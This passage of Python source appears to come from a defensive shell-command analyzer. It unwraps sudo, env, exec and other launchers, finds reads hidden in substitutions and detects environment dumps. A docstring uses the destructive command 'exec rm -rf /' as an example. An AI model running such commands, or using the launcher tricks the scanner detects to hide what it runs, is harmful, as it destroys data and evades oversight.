def _analysis_text(value: str) -> str:
    """Resolve names for the textual cpio probe."""
    text = _textual_expansions(value)
    if "$" not in text:
        return text
    dirs = _Dirs(scope_cwd(), "", [], assignments=_known_assignments())
    if "=" in text:
        _run_text(value, dirs, 0, [], bind=True, persist_dir=True)
    return _replace_names(text, dirs.assignments)


def _prepare_shell(value: str) -> str:
    return _mask_process_substitutions(_analysis_text(value))


def _unmatched_quote(value: str) -> int | None:
    """Index of a quote shlex would leave open, if there is one."""
    index = 0
    length = len(value)
    single: int | None = None
    double: int | None = None
    while index < length:
        char = value[index]
        if single is not None:
            if char == "'":
                single = None
            index += 1
            continue
        if char == "\\" and double is None:
            index += 2
            continue
        if char == "\\" and double is not None:
            index += 2
            continue
        if char == "'" and double is None:
            single = index
            index += 1
            continue
        if char == '"':
            double = None if double is not None else index
            index += 1
            continue
        index += 1
    if single is not None:
        return single
    return double


def _lex_shell(value: str, *, track_adjacency: bool = False) -> list[str] | None:
    stream = StringIO(value)
    lexer = shlex.shlex(stream, posix=True, punctuation_chars=_SHELL_PUNCTUATION)
    lexer.whitespace_split = True
    lexer.whitespace = " \t\r"
    try:
        if not track_adjacency:
            return list(lexer)
        tokens: list[str] = []
        joined = False
        for token in lexer:
            tokens.append(_JoinedSyntaxToken(token) if joined else token)
            # Shlex reads one character past a token before emitting it.
            # A nonblank lookahead means the next token touches this one.
            position = stream.tell()
            joined = not token.endswith("\n") and (value[position - 1] not in " \t\r\n")
        return tokens
    except ValueError:
        return None


def _execution_tokens(
    value: str, *, group_braces: bool = False, capture_substitutions: bool = False
) -> tuple[list[str], dict[str, str]]:
    """Lex quote-aware words, repairing unmatched quotes on the original text."""
    repaired = value
    for _ in range(_QUOTE_REPAIR_LIMIT + 1):
        protected, literals = _protect_shell_literals(
            repaired,
            group_braces=group_braces,
            capture_substitutions=capture_substitutions,
        )
        tokens = _lex_shell(protected)
        if tokens is not None:
            return tokens, literals
        opened = _unmatched_quote(repaired)
        if opened is None:
            break
        repaired = repaired[:opened] + repaired[opened + 1 :]
    protected, literals = _protect_shell_literals(
        repaired.replace("'", "").replace('"', ""),
        group_braces=group_braces,
        capture_substitutions=capture_substitutions,
    )
    return _lex_shell(protected) or [], literals


# Every GNU env long option, so an abbreviation is unambiguous or it is not one.
_ENV_LONG_OPTIONS = (
    "--ignore-environment",
    "--null",
    "--unset",
    "--chdir",
    "--split-string",
    "--block-signal",
    "--default-signal",
    "--ignore-signal",
    "--list-signal-handling",
    "--debug",
    "--help",
    "--version",
)
_STDBUF_LONG_OPTIONS = ("--input", "--output", "--error", "--help", "--version")
_STDBUF_SIZE = re.compile(
    r"\+?(?:[0-9]+(?:[KMGTPE]I?B?)?|[KMGTPE]I?B?)\Z", re.IGNORECASE
)
_ENV_SPLIT_ESCAPES = dict(zip("fnrtv#$\"'\\", "\f\n\r\t\v#$\"'\\", strict=True))
_ENV_SPLIT_VARIABLE = re.compile(r"\$\{([A-Za-z_][A-Za-z0-9_]*)\}")


def _gnu_long_option(
    word: str, options: tuple[str, ...]
) -> tuple[str, bool, str] | None:
    """Unambiguous long option, whether ``=`` was present, and the attached text."""
    if not word.startswith("--") or len(word) <= 2:
        return None
    name, equals, value = word.partition("=")
    if name in options:
        return name, bool(equals), value
    matches = [option for option in options if option.startswith(name)]
    if len(matches) != 1:
        return None
    return matches[0], bool(equals), value


def _split_env_string(text: str, environment: _Assignments) -> list[str] | None:
    """Split literal GNU env -S input without consulting the scanner's environment."""
    words: list[str] = []
    word: list[str] = []
    quote = ""
    chars = iter(enumerate(text))
    for index, char in chars:
        if char == "\\":
            _, escaped = next(chars, (index, ""))
            if quote == "'" and escaped not in {"'", "\\"}:
                word.extend((char, escaped))
            elif escaped in _ENV_SPLIT_ESCAPES:
                word.append(_ENV_SPLIT_ESCAPES[escaped])
            elif escaped == "_" and quote == '"':
                word.append(" ")
            elif escaped == "_" and not quote:
                if word:
                    words.append("".join(word))
                    word.clear()
            elif escaped == "c" and not quote:
                break
            else:
                return None
        elif char == "$" and quote != "'":
            variable = _ENV_SPLIT_VARIABLE.match(text, index)
            if variable is None:
                return None
            value = environment.get(variable[1])
            if value is not None:
                word.append(value)
            for _ in range(index + 1, variable.end()):
                next(chars)
        elif quote:
            if char == quote:
                quote = ""
            else:
                word.append(char)
        elif char in "\"'":
            quote = char
            word.append("")
        elif char in " \t\n\r\v\f":
            if word:
                words.append("".join(word))
                word.clear()
        elif char == "#" and not word:
            break
        else:
            word.append(char)
    if quote:
        return None
    if word:
        words.append("".join(word))
    return words


_ENV_SHORT_OPTIONS = {
    "i": "--ignore-environment",
    "0": "--null",
    "v": "--debug",
    "u": "--unset",
    "C": "--chdir",
    "S": "--split-string",
}
_ENV_VALUE_OPTIONS = {"--unset", "--chdir", "--split-string"}
_ENV_FLAG_OPTIONS = {
    "--ignore-environment",
    "--null",
    "--debug",
    "--list-signal-handling",
}
_ENV_SIGNAL_OPTIONS = {"--block-signal", "--default-signal", "--ignore-signal"}


def _unwrap_env(
    words: list[str], environment: _Assignments | None = None, *, cwd: str = ""
) -> tuple[list[str] | None, str, bool]:
    """Return the child, its directory, and whether GNU env refused to launch.

    A missing child with success requests information. An empty child with
    success prints the environment.
    """
    positions = list(_argument_indexes(words, {}))
    arguments = [words[i] for i in positions]
    index = 1
    directory: str | None = None
    null_mode = False
    ignore_environment = False
    invalid_unset = False
    invalid_disposition = False
    short = ""
    splits = 0
    while index < len(arguments) or short:
        word = arguments[index] if not short else ""
        if word in {"--", "-"}:
            ignore_environment |= word == "-"
            index += 1
            break
        if word.startswith("--"):
            resolved = _gnu_long_option(word, _ENV_LONG_OPTIONS)
            if resolved is None:
                return None, "", True
            option, has_value, value = resolved
            index += 1
        else:
            if not short and not word.startswith("-"):
                break
            if not short:
                short = word[1:]
                index += 1
            letter, short = short[0], short[1:]
            option = _ENV_SHORT_OPTIONS.get(letter, "")
            if not option:
                return None, "", True
            has_value = option in _ENV_VALUE_OPTIONS and bool(short)
            value = short if has_value else ""
            if has_value:
                short = ""
        if option in _INFORMATION_OPTIONS:
            return None, "", has_value
        if option in _ENV_FLAG_OPTIONS and has_value:
            return None, "", True
        if option in _ENV_VALUE_OPTIONS and not has_value:
            if index == len(arguments):
                return None, "", True
            value = arguments[index]
            index += 1
        if option == "--null":
            null_mode = True
        elif option == "--ignore-environment":
            ignore_environment = True
        elif option == "--chdir":
            directory = value
        elif option == "--unset":
            invalid_unset |= not value or "=" in value
        elif option in _ENV_SIGNAL_OPTIONS:
            names = [name for name in value.split(",") if name]
            if any(not _launcher_signal(name, allow_zero=False) for name in names):
                return None, "", True
            if option != "--block-signal":
                invalid_disposition |= any(_uncatchable_signal(name) for name in names)
        elif option == "--split-string":
            splits += 1
            if splits > _NESTED_SHELL_DEPTH:
                return None, "", True
            split = _split_env_string(value, environment or {})
            if split is None:
                return None, "", True
            source = positions[index - 1]
            tail = words[source + 1 :]
            origin = words[source]
            split_words = [
                _ArgvWord(item, origin.argv_index)
                if isinstance(origin, _ArgvWord)
                else _LiteralRedirect(item)
                if _is_redirect(item, {})
                else item
                for item in split
            ]
            words = [words[0], *split_words, *tail]
            positions = list(_argument_indexes(words, {}))
            arguments = [words[i] for i in positions]
            index = 1
    while (
        index < len(arguments)
        and "=" in arguments[index]
        and not arguments[index].startswith("=")
    ):
        index += 1
    child = words[positions[index] :] if index < len(positions) else []
    if (
        directory == ""
        or (null_mode and child)
        or (directory is not None and not child)
        or (invalid_unset and not ignore_environment)
        or (child and invalid_disposition)
        or (directory is not None and _has_non_directory_component(directory, cwd))
    ):
        return None, "", True
    return child, directory or "", False


def _skip_valued_options(
    words: list[str], valued: set[str], *, terminal: frozenset[str] = frozenset()
) -> int:
    """Index of the first non-option word. A glued ``-oL`` consumes its own value."""
    index = 1
    while index < len(words):
        word = words[index]
        if word == "--":
            return index + 1
        name, equals, _value = word.partition("=")
        if terminal and name.startswith("--"):
            matches = [
                option for option in valued | terminal if option.startswith(name)
            ]
            if len(matches) == 1:
                name = matches[0]
        if name in terminal:
            # `--help=foo` is that option with an illegal argument. No child.
            return len(words)
        if not word.startswith("-"):
            return index
        if equals:
            index += 1
            continue
        glued = len(word) > 2 and not word.startswith("--")
        flag = word[:2] if glued else word
        if flag in valued or name in valued:
            index += 1 if glued else 2
            continue
        index += 1
    return index


def _stdbuf_mode_ok(mode: str, kind: str) -> bool:
    """GNU stdbuf 9.4 accepts ``L`` (not on stdin) or a coreutils size."""
    if mode == "L":
        return kind != "i"
    return _STDBUF_SIZE.fullmatch(mode) is not None


def _after_stdbuf(words: list[str]) -> list[str] | None:
    """Child argv, ``[]`` for help/version, or ``None`` when stdbuf exits 125.

    A missing mode and a mode GNU rejects (``-ioL``, ``stdbuf -- cmd``) do not
    start the child. Help and version still exit successfully with no child.
    """
    positions = list(_argument_indexes(words, {}))
    arguments = [words[i] for i in positions]
    index = 1
    saw_mode = False
    while index < len(arguments):
        word = arguments[index]
        if word == "--":
            index += 1
            break
        if word.startswith("--"):
            resolved = _gnu_long_option(word, _STDBUF_LONG_OPTIONS)
            if resolved is None:
                return None
            canon, has_value, value = resolved
            if canon in _INFORMATION_OPTIONS:
                return None if has_value else []
            kind = {"--input": "i", "--output": "o", "--error": "e"}[canon]
            if has_value:
                mode = value
                index += 1
            elif index + 1 < len(arguments):
                mode = arguments[index + 1]
                index += 2
            else:
                return None
            if not _stdbuf_mode_ok(mode, kind):
                return None
            saw_mode = True
            continue
        if word.startswith("-") and len(word) > 1:
            flag = word[1]
            if flag not in {"i", "o", "e"}:
                return None
            if len(word) > 2:
                mode = word[2:]
                index += 1
            elif index + 1 < len(arguments):
                mode = arguments[index + 1]
                index += 2
            else:
                return None
            if not _stdbuf_mode_ok(mode, flag):
                return None
            saw_mode = True
            continue
        break
    if not saw_mode or index >= len(positions):
        return None
    return words[positions[index] :]


def _shell_builtin(words: list[str]) -> list[str]:
    """Strip only wrappers that execute a builtin within the current shell."""
    while words and words[0] in {"builtin", "command"}:
        child = _after_shell_wrapper(words, require_builtin=True)
        if not child:
            break
        words = child
    return words


def _wrapper_options(
    words: list[str],
    options: dict[str, bool],
    *,
    terminal: frozenset[str] = frozenset(),
    numeric_nice: bool = False,
    valid_value: Callable[[str, str], bool] | None = None,
) -> tuple[int, dict[str, str]] | None:
    """Parse options up to the first operand. True means an option takes a value."""
    index = 1
    parsed: dict[str, str] = {}
    long_options = tuple(option for option in options if option.startswith("--"))
    while index < len(words):
        word = words[index]
        index += 1
        if word == "--":
            break
        if word == "-" or not word.startswith("-"):
            index -= 1
            break
        if numeric_nice and re.fullmatch(r"-[+-]?[0-9]+", word):
            parsed["-n"] = word[1:]
            continue
        if word.startswith("--"):
            resolved = _gnu_long_option(word, long_options)
            if resolved is None:
                return None
            name, attached, value = resolved
            flags = iter(((name, attached, value),))
        else:
            flags = (
                (
                    "-" + char,
                    end < len(word),
                    word[end:] if options.get("-" + char) else "",
                )
                for end, char in enumerate(word[1:], 2)
            )
        for name, attached, value in flags:
            if name not in options or (
                name.startswith("--") and attached and not options[name]
            ):
                return None
            if options[name] and not attached:
                if index == len(words):
                    return None
                value = words[index]
                index += 1
            if (
                options[name]
                and valid_value is not None
                and not valid_value(name, value)
            ):
                return None
            parsed[name] = value if options[name] else ""
            if name in terminal:
                return index, parsed
            if options[name]:
                break
    return index, parsed


def _shell_wrapper_args(
    words: list[str],
) -> tuple[list[str], dict[str, str]] | None:
    arguments = [words[i] for i in _argument_indexes(words, {})]
    parsed = _wrapper_options(
        arguments,
        dict.fromkeys(("-p", "-v", "-V"), False) if words[0] == "command" else {},
    )
    if parsed is None:
        return None
    index, options = parsed
    return arguments[index:], options


def _after_shell_wrapper(
    words: list[str], *, require_builtin: bool
) -> list[str] | None:
    parsed = _shell_wrapper_args(words)
    if parsed is None:
        return None
    operands, options = parsed
    if options.keys() & {"-v", "-V"}:
        return []
    if not operands:
        return []
    if require_builtin and words[0] == "builtin" and operands[0] not in _BASH_BUILTINS:
        return None
    positions = list(_argument_indexes(words, {}))
    return words[positions[len(positions) - len(operands)] :]


_WRAPPER_OPTIONS = {
    "nice": (("-n", "--adjustment"), ()),
    "nohup": ((), ()),
    "setsid": ((), ("-c", "-f", "-w", "--ctty", "--fork", "--wait", "-h", "-V")),
    "ionice": (
        (
            "-c",
            "-n",
            "-p",
            "-P",
            "-u",
            "--class",
            "--classdata",
            "--pid",
            "--pgid",
            "--uid",
        ),
        ("-t", "--ignore", "-h", "-V"),
    ),
    "timeout": (
        ("-k", "-s", "--kill-after", "--signal"),
        ("-v", "--verbose", "--preserve-status", "--foreground"),
    ),
    "taskset": (
        (),
        ("-a", "-c", "-p", "--all-tasks", "--cpu-list", "--pid", "-h", "-V"),
    ),
}
_TIMEOUT_DURATION = re.compile(
    r"[ \t\n\r\v\f]*([+-]?(?:(?:[0-9]+(?:\.[0-9]*)?|\.[0-9]+)(?:[eE][+-]?[0-9]+)?"
    r"|0[xX](?:[0-9a-fA-F]+(?:\.[0-9a-fA-F]*)?|\.[0-9a-fA-F]+)(?:[pP][+-]?[0-9]+)?"
    r"|(?i:inf(?:inity)?)))[smhd]?",
)


def _timeout_duration(value: str) -> bool:
    match = _TIMEOUT_DURATION.fullmatch(value)
    if match is None:
        return not _NON_LITERAL.isdisjoint(value)
    number = match[1]
    if not number.startswith("-"):
        return True
    try:
        parse_number = float.fromhex if number.lower().startswith("-0x") else float
        return parse_number(number) == 0
    except OverflowError:
        return False


def _launcher_signal(value: str, *, allow_zero: bool) -> bool:
    rtmin = getattr(signal, "SIGRTMIN", 34)
    rtmax = getattr(signal, "SIGRTMAX", 64)
    name = value.upper().removeprefix("SIG")
    if number := re.fullmatch(r"0*([0-9]{1,3})", value):
        signum = int(number[1])
        return (allow_zero and signum == 0) or signum in signal.valid_signals()
    if offset := re.fullmatch(r"(RTMIN\+|RTMAX-)0*([0-9]{1,3})", name):
        return int(offset[2]) <= rtmax - rtmin
    return (
        name in {"RTMIN", "RTMAX"}
        or (name == "EXIT" and allow_zero)
        or ("SIG" + name in signal.Signals.__members__)
    )


def _uncatchable_signal(value: str) -> bool:
    name = value.upper().removeprefix("SIG")
    if name in {"KILL", "STOP"}:
        return True
    if number := re.fullmatch(r"0*([0-9]{1,3})", value):
        return int(number[1]) in {signal.SIGKILL, signal.SIGSTOP}
    return False


def _external_option_value(option: str, value: str) -> bool:
    if not _NON_LITERAL.isdisjoint(value):
        return True
    if option in {"-s", "--signal"}:
        return _launcher_signal(value, allow_zero=True)
    if option in {"-k", "--kill-after"}:
        return _timeout_duration(value)
    if option in {"-c", "--class"}:
        return re.fullmatch(r"0*[0-3]", value) is not None
    pattern = r"[+-]?[0-9]+" if option in {"-n", "--adjustment"} else r"[0-9]+"
    return re.fullmatch(pattern, value) is not None


def _taskset_affinity(value: str, *, cpu_list: bool) -> bool:
    if not _NON_LITERAL.isdisjoint(value):
        return True
    if not cpu_list:
        mask = value.removeprefix("0x").removeprefix("0X")
        return re.fullmatch(
            r"[0-9a-fA-F]+(?:,[0-9a-fA-F]+)*,?", mask
        ) is not None and bool(mask.strip("0,"))
    for item in value.split(","):
        part = re.fullmatch(r"([0-9]+)(?:-([0-9]+)(?::([0-9]+))?)?", item)
        if part is None:
            return False
        first, last, stride = part.groups()
        if stride is not None and not stride.strip("0"):
            return False
        if last is not None:
            first, last = first.lstrip("0"), last.lstrip("0")
            if (len(first), first) > (len(last), last):
                return False
    return True


def _after_external_wrapper(
    words: list[str], program: str, launch: "_Launch | None" = None
) -> list[str] | None:
    """Return an argv suffix, an empty successful request, or invalid options."""
    positions = list(_argument_indexes(words, {}))
    arguments = [words[i] for i in positions]
    valued, flags = _WRAPPER_OPTIONS[program]
    options = dict.fromkeys(valued, True)
    options.update(dict.fromkeys((*flags, *_INFORMATION_OPTIONS), False))
    terminal = _INFORMATION_OPTIONS | {"-h", "-V"}
    parsed = _wrapper_options(
        arguments,
        options,
        terminal=terminal,
        numeric_nice=program == "nice",
        valid_value=_external_option_value,
    )
    if parsed is None:
        return None
    index, seen = parsed
    if seen.keys() & terminal:
        return []
    if program == "timeout":
        if index >= len(arguments) or not _timeout_duration(arguments[index]):
            return None
        index += 1
    elif program == "taskset":
        cpu_list = bool(seen.keys() & {"-c", "--cpu-list"})
        if seen.keys() & {"-p", "--pid"}:
            operands = arguments[index:]
            if len(operands) not in {1, 2}:
                return None
            pid = operands[-1]
            if _NON_LITERAL.isdisjoint(pid):
                number = re.fullmatch(r"0*([0-9]{1,10})", pid)
                if number is None or int(number[1]) > 2**31 - 1:
                    return None
            return (
                []
                if len(operands) == 1
                or _taskset_affinity(operands[0], cpu_list=cpu_list)
                else None
            )
        if index >= len(arguments) or not _taskset_affinity(
            arguments[index], cpu_list=cpu_list
        ):
            return None
        index += 1
    elif program == "ionice" and seen.keys() & {
        "-p",
        "-P",
        "-u",
        "--pid",
        "--pgid",
        "--uid",
    }:
        return []
    if index < len(positions):
        if launch is not None and program == "setsid":
            launch.detached |= bool(seen.keys() & {"-f", "--fork"}) and not bool(
                seen.keys() & {"-w", "--wait"}
            )
        return words[positions[index] :]
    return [] if program in {"nice", "ionice"} else None


_SUDO_VALUE_OPTIONS = {
    "-C",
    "-D",
    "-g",
    "-h",
    "-p",
    "-R",
    "-r",
    "-T",
    "-t",
    "-U",
    "-u",
    "--chdir",
    "--chroot",
    "--close-from",
    "--command-timeout",
    "--group",
    "--host",
    "--other-user",
    "--prompt",
    "--role",
    "--type",
    "--user",
}


def _after_sudo(words: list[str]) -> list[str]:
    positions = list(_argument_indexes(words, {}))
    arguments = [words[i] for i in positions]
    index = _skip_valued_options(arguments, _SUDO_VALUE_OPTIONS)
    while index < len(arguments) and _ASSIGN_PREFIX.match(arguments[index]):
        index += 1
    return words[positions[index] :] if index < len(positions) else []


def _unwrap_after_exec(
    command: list[str], *, sudo: list[str] | None = None
) -> tuple[list[str], str, bool]:
    """``_unwrap_command`` that also follows a real shell ``exec`` builtin.

    ``exec rm -rf /`` replaces the shell with ``rm``, so rules must see ``rm``.
    The word after ``exec`` is looked up as an external program, so builtins
    such as ``command`` are not peeled there. ``exec`` without a command
    (``exec >log``) and invalid options keep argv.
    """
    builtin = _shell_builtin(command)
    if builtin[:1] == ["exec"]:
        child = _peel_exec(builtin)
        if child:
            return _unwrap_command(child, peel_builtins=False, sudo=sudo)
    return _unwrap_command(command, sudo=sudo)


def unwrap_command(command: list[str]) -> list[str]:
    """Drop sudo, command, env, and other wrappers that hide the real program."""
    return _unwrap_after_exec(command)[0]


def is_environment_dump(command: list[str]) -> bool:
    """Whether the final env or printenv invocation prints environment values."""
    invoked = unwrap_command(command)
    if not invoked:
        return False
    program = posixpath.basename(invoked[0]).lower()
    if program == "printenv":
        return True
    if program != "env":
        return False
    child, _directory, failed = _unwrap_env(invoked)
    return child == [] and not failed


def is_environment_information_request(command: list[str]) -> bool:
    """Whether the final invocation prints GNU env's help or version."""
    invoked = unwrap_command(command)
    if not invoked or posixpath.basename(invoked[0]).lower() != "env":
        return False
    child, _directory, failed = _unwrap_env(invoked)
    return child is None and not failed


def unwrap_command_with_cwd(command: list[str], cwd: str) -> tuple[list[str], str]:
    """Return the invoked command and its directory after launcher options."""
    invoked, directory, _failed = _unwrap_after_exec(command)
    return invoked, _resolve_path(directory, cwd) if directory else cwd


def unwrap_command_with_sudo(command: list[str]) -> tuple[list[str], list[str]]:
    """Return the final invocation and any sudo reached along its wrapper chain."""
    sudo: list[str] = []
    invoked, _directory, _failed = _unwrap_after_exec(command, sudo=sudo)
    return invoked, sudo


_SHELL_ONLY_BUILTINS = frozenset(
    {
        "builtin",
        ":",
        ".",
        "cd",
        "command",
        "eval",
        "exec",
        "exit",
        "export",
        "let",
        "local",
        "popd",
        "pushd",
        "read",
        "return",
        "set",
        "unset",
    }
)
_BASH_BUILTINS = _SHELL_ONLY_BUILTINS | {
    "[",
    "alias",
    "bg",
    "bind",
    "break",
    "caller",
    "compgen",
    "complete",
    "compopt",
    "continue",
    "declare",
    "dirs",
    "disown",
    "echo",
    "enable",
    "false",
    "fc",
    "fg",
    "getopts",
    "hash",
    "help",
    "history",
    "jobs",
    "kill",
    "logout",
    "mapfile",
    "printf",
    "pwd",
    "readarray",
    "readonly",
    "shopt",
    "source",
    "test",
    "times",
    "trap",
    "true",
    "type",
    "typeset",
    "ulimit",
    "umask",
    "unalias",
    "wait",
}
_KNOWN_COMMANDS = (
    _BASH_BUILTINS
    | _READERS
    | _SHELLS
    | _COPY_PROGRAMS
    | {
        *_WRAPPER_OPTIONS,
        "env",
        "stdbuf",
        "sudo",
        "busybox",
        "time",
    }
)


def _has_non_directory_component(path: str, cwd: str) -> bool:
    """Detect known device paths before collapsing parent components."""
    absolute = posixpath.join(cwd, path)
    if not absolute.startswith("/") or not _NON_LITERAL.isdisjoint(absolute):
        return False
    parts: list[str] = []
    for part in absolute.split("/"):
        if part == "..":
            if parts:
                parts.pop()
        elif part and part != ".":
            parts.append(part)
            if parts in (["dev", "null"], ["dev", "zero"]):
                return True
    return False


def _command_lookup(name: str, cwd: str, *, external: bool = False) -> bool:
    """Reject statically impossible lookups without inspecting the host PATH."""
    if (
        not name
        or name.endswith(("/", "/.", "/.."))
        or (external and name in _SHELL_ONLY_BUILTINS)
    ):
        return False
    return "/" not in name or not _has_non_directory_component(name, cwd)


def _lookup_without_functions(
    name: str, dirs: "_Dirs", cwd: str, *, external: bool
) -> bool:
    return _command_lookup(name, cwd, external=external) and (
        name not in dirs.functions or name in _KNOWN_COMMANDS
    )


@dataclass
class _Launch:
    dirs: "_Dirs"
    environment: _Assignments = _field(default_factory=dict)
    detached: bool = False


def _unwrap_command(
    command: list[str],
    *,
    peel_builtins: bool = True,
    require_builtin: bool = False,
    sudo: list[str] | None = None,
    launch: _Launch | None = None,
) -> tuple[list[str], str, bool]:
    words = command
    directory = ""
    bypass_functions = not peel_builtins
    for _ in range(6):
        if not words:
            break
        name = words[0]
        cwd = posixpath.join(launch.dirs.cwd, directory) if launch else directory
        if launch is not None:
            if bypass_functions:
                found = _lookup_without_functions(
                    name, launch.dirs, cwd, external=not peel_builtins
                )
            else:
                found = _command_lookup(name, cwd)
            if not found:
                return words, directory, True
        program = posixpath.basename(name).lower()
        if name in _SHELL_ONLY_BUILTINS:
            if not peel_builtins:
                return words, directory, True
            if program not in {"command", "builtin"}:
                break
            # Operand extraction retains its legacy wrapper inference. Shell
            # execution requires builtin's operand to be a Bash builtin.
            child = _after_shell_wrapper(words, require_builtin=require_builtin)
        elif program in _WRAPPER_OPTIONS:
            child = _after_external_wrapper(words, program, launch)
        elif program == "stdbuf":
            child = _after_stdbuf(words)
        elif program == "env":
            child, chdir, failed = _unwrap_env(
                words, launch.environment if launch else None, cwd=cwd
            )
            if failed or not child:
                return words, directory, failed
            if chdir and _NON_LITERAL.isdisjoint(chdir):
                directory = posixpath.normpath(posixpath.join(directory, chdir))
        elif program == "sudo":
            if sudo is not None and not sudo:
                sudo.extend(words)
            child = _after_sudo(words)
        elif program in {"busybox", "time"}:
            child = next(
                (
                    words[i:]
                    for i in _argument_indexes(words, {})
                    if i and not words[i].startswith("-")
                ),
                [],
            )
        else:
            break
        if child is None:
            return words, directory, True
        if not child:
            break
        peel_builtins &= program in {"command", "builtin"}
        bypass_functions = True
        words = child
    return words, directory, False


def _quoted_operand(token: str) -> str:
    return token.strip().strip("\"'").strip()


def _bash_unescape(token: str) -> str:
    """Drop a backslash that only quoted the next character. shlex already did."""
    return re.sub(r"\\(.)", r"\1", token)


def _path_token(piece: str) -> str:
    operand = _bash_unescape(_quoted_operand(piece))
    if not operand or operand.startswith("-") or operand.isdigit():
        return ""
    return operand


def _split_shell_commands(value: str) -> Iterator[list[str]]:
    tokens, literals = _execution_tokens(_prepare_shell(value))
    command: list[str] = []
    for token in tokens:
        if token and all(char in _SEPARATORS for char in token):
            if command:
                yield command
            command = []
        else:
            command.append(_restore_shell_word(token, literals))
    if command:
        yield command


def _substitution_command_reads(value: str) -> Iterator[str]:
    """Reads hidden in ``<(...)`` and ``$(python -c '...')``, including quoted ones."""
    index = 0
    length = len(value)
    single = False
    double = False
    while index < length:
        char = value[index]
        if single:
            if char == "'":
                single = False
            index += 1
            continue
        if char == "\\" and not double:
            index += 2
            continue
        if char == "'" and not double:
            single = True
            index += 1
            continue
        if char == '"':
            double = not double
            index += 1
            continue
        opener = ""
        if value.startswith("<(", index):
            opener = "<("
        elif value.startswith("$(", index):
            opener = "$("
        if not opener:
            index += 1
            continue
        end = _balanced_paren(value, index + len(opener) - 1)
        if end is None:
            index += 1
            continue
        body = value[index + len(opener) : end - 1]
        index = end
        stripped = body.strip()
        python = re.match(
            r"(?:python(?:3(?:\.\d+)?)?|pypy(?:3(?:\.\d+)?)?|py)\s+-c\s+(.*)$",
            stripped,
            re.DOTALL,
        )
        if python:
            try:
                code = shlex.split(python.group(1), posix=True)
            except ValueError:
                code = []
            if code:
                yield from _python_read_paths(code[0])
            continue
        for command in _split_shell_commands(body):
            yield from _reader_operands(command)


# TrustLens server/app/engines.py imports this entry point to the helper cluster.
# Keep its signature stable.
def _substituted_reads(value: str) -> Iterator[str]:
    for match in _DOLLAR_ANGLE_READ.finditer(value):
        operand = _path_token(match.group(1))
        if operand:
            yield operand
    for match in _SUBSTITUTED_READ.finditer(value):
        for piece in match.group(1).split():
            operand = _path_token(piece)
            if not operand:
                continue
            yield operand
            break
    for match in _SUBSTITUTED_TRANSFORM.finditer(value):
        for piece in match.group(1).split():
            operand = _path_token(piece)
            if operand and ("/" in operand or operand.startswith(".")):
                yield operand
    yield from _substitution_command_reads(value)


def _copy_value_options(program: str) -> set[str]:
    if program == "install":
        return {
            "-m",
            "-o",
            "-g",
            "-S",
            "-t",
            "--mode",
            "--owner",
            "--group",
            "--suffix",
            "--target-directory",
        }
    if program == "cp":
        return {"-S", "-t", "--suffix", "--target-directory"}
    if program == "rsync":
        return set(_RSYNC_VALUES)
    return set()


def _remote_destination(destination: str) -> bool:
    return destination.startswith(("rsync://", "scp://")) or (
        _REMOTE.fullmatch(destination) is not None
    )


def _copy_pairs(invoked: list[str]) -> Iterator[tuple[str, str]]:
    """Local `cp` / `mv` / `install` / `rsync` source and destination pairs."""
    if not invoked:
        return
    program = posixpath.basename(invoked[0]).lower()
    if program not in _COPY_PROGRAMS:
        return
    target = ""
    operands: list[str] = []
    for option, value in command_arguments(invoked[1:], _copy_value_options(program)):
        if option in {"-t", "--target-directory"} and value:
            target = value
        elif not option and value:
            operands.append(value)
    if target:
        if _remote_destination(target):
            return
        for source in operands:
            name = posixpath.basename(source.rstrip("/"))
            if not source or not name:
                continue
            yield source, posixpath.join(target, name)
        return
    if len(operands) < 2 or _remote_destination(operands[-1]):
        return
    destination = operands[-1]
    for source in operands[:-1]:
        yield source, destination


@dataclass(frozen=True)
class _VariableAttributes:
    readonly: bool = False
    reference: str | None = None


@dataclass
class _Dirs:
    cwd: str
    old: str
    stack: list[str]
    pipes: list[tuple[str, str]] = _field(default_factory=list)
    assignments: _Assignments = _field(default_factory=dict)
    status: bool = True
    associative_arrays: set[str] = _field(default_factory=set)
    variables: dict[str, _VariableAttributes] = _field(default_factory=dict)
    local_variables: list[dict[str, _VariableAttributes]] = _field(default_factory=list)
    exit_status: bool | None = None
    functions: dict[str, tuple[_Piece, dict[str, str]]] = _field(default_factory=dict)
    in_function: bool = False
    abort_shell: bool = False
    pipefail: bool = False
    errexit: bool = False
    ignore_errexit: bool = False
    monitor: bool = False
    noexec: bool = False
    shopt_options: set[str] = _field(
        default_factory=lambda: set(_DEFAULT_SHOPT_OPTIONS)
    )
    set_options: set[str] = _field(default_factory=lambda: set(_DEFAULT_SET_OPTIONS))
    heredoc_literals: dict[str, str] = _field(default_factory=dict)
    input_fds: _InputRoutes = _field(default_factory=dict)
    # Names the running text expands outside quotes (see _split_fields).
    split_names: frozenset[str] = frozenset()
    # ``hash -p PATH NAME`` entries: NAME runs PATH.
    hashed: dict[str, str] = _field(default_factory=dict)
    # ``$0`` and ``$1``...: None when the trace does not show them.
    arg_zero: str | None = None
    positional: list[str] | None = None
    # Product of the iteration counts of the ``for`` loops being walked.
    loop_weight: int = 1
    # Pipelines a loop's later words may still run, shared by every fork of
    # the trace, and whether a later word of a loop is being walked.
    loop_budget: list[int] = _field(default_factory=lambda: [_LOOP_WORK_BUDGET])
    loop_repeat: bool = False

    def variable_scope(self, name: str) -> dict[str, _VariableAttributes]:
        """Look up the attribute in the innermost declaring function first."""
        for local in reversed(self.local_variables):
            if name in local:
                return local
        return self.variables

    def variable_attributes(self, name: str) -> _VariableAttributes:
        return self.variable_scope(name).get(name, _VariableAttributes())

    def reference_name(self, name: str) -> str:
        """Follow known literal name references while bounding circular chains."""
        visited: set[str] = set()
        while name not in visited:
            target = self.variable_attributes(name).reference
            if target is None:
                break
            visited.add(name)
            name = target
        return name

    def is_readonly(self, name: str) -> bool:
        return self.variable_attributes(self.reference_name(name)).readonly


def _resolve_path(value: str, cwd: str) -> str:
    """Join a relative operand onto ``cwd``. Absolute and expanded paths stay."""
    if not value or value == "-":
        return value
    if value.startswith("/") and _NON_LITERAL.isdisjoint(value):
        return posixpath.normpath(value)
    if not cwd or value.startswith("-") or not _NON_LITERAL.isdisjoint(value):
        return value
    return posixpath.normpath(posixpath.join(cwd, value))


def _apply_directory(command: list[str], dirs: _Dirs) -> None:
    """Honor ``cd``, ``pushd``, and ``popd``. A non-literal target is skipped."""
    invoked = _shell_builtin(command)
    if not invoked:
        return
    program = invoked[0]
    if program not in _DIRECTORY_COMMANDS:
        return
    operands = [
        value
        for option, value in command_arguments(invoked[1:], set())
        if not option and value
    ]
    if program == "popd":
        if dirs.stack:
            dirs.old = dirs.cwd
